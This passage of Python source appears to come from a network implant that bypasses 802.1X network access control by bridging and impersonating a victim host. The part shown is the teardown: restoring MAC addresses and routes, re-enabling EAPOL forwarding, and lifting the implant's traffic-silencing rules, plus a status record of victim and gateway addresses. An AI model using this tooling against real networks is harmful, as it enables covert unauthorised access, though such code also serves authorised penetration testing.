            state = Path("/tmp/.raccoon_bridge_nf_state")
            if state.exists():
                state.unlink()
        except Exception:
            pass

        if self._mac_taken:
            # The address the bridge had when this sequence changed it,
            # and **only** when it changed it: `implant_mac` is the
            # upstream NIC's and a bridge takes the lowest of its ports',
            # so writing that was a change of its own -- on the refusal
            # path, where nothing had been changed at all.
            _run_quiet(f"ip link set {self.bridge} down")
            _run_quiet(
                f"ip link set dev {self.bridge} address {self._mac_taken}")
            _run_quiet(f"ip link set {self.bridge} up")
            self._mac_taken = None

        # **And the default routes this sequence displaced, last of the
        # three.** `ip route replace default` deleted one silently and
        # `ip link set <bridge> down` deleted every route through the
        # bridge -- so without this the teardown left the device with no
        # way off the box at all. After the bounce above and not before
        # it, because that bounce deletes them again: the first form of
        # this restored the right routes three commands too early and
        # measured as having done nothing.
        for flag, route in self._route_displaced:
            _run_quiet("ip %sroute replace %s"
                       % (flag + " " if flag else "", route))
        self._route_displaced = []
        if self._keep_addr_was is not None:
            _run_quiet("sysctl -w net.ipv6.conf.%s.keep_addr_on_down=%s"
                       % (self.bridge, self._keep_addr_was))
            self._keep_addr_was = None

        # Re-enable EAPOL forwarding (was not flushed from filter table)
        self.enable_eapol_forwarding()

        # **And let this implant's own traffic out again, last of all.**
        # `_go_silent`'s four OUTPUT DROPs are in the *filter* tables,
        # which nothing above flushes -- `-t nat` is a different table --
        # so every caller of `stop()` that was not `apply_rewrite_rules`
        # left them behind: an implant whose own output was dropped on
        # both interfaces, for good, by the teardown that was meant to
        # put it back. Last rather than first because `_go_silent` exists
        # to keep traffic off the wire while the bridge is wearing the
        # host's address, and the restore of this implant's own MAC is
        # three lines above.
        self._go_live()
        self._installed = False

        self._phase = "idle"
        logger.info("NAC bypass rules cleared, original MAC restored, bridge transparent")

    @property
    def status(self) -> dict:
        return {
            "phase": self._phase,
            "victim_mac": self.victim_mac,
            "victim_ip": self.victim_ip,
            "gateway_mac": self.gateway_mac,
            "gateway_ip": self.gateway_ip,
        }
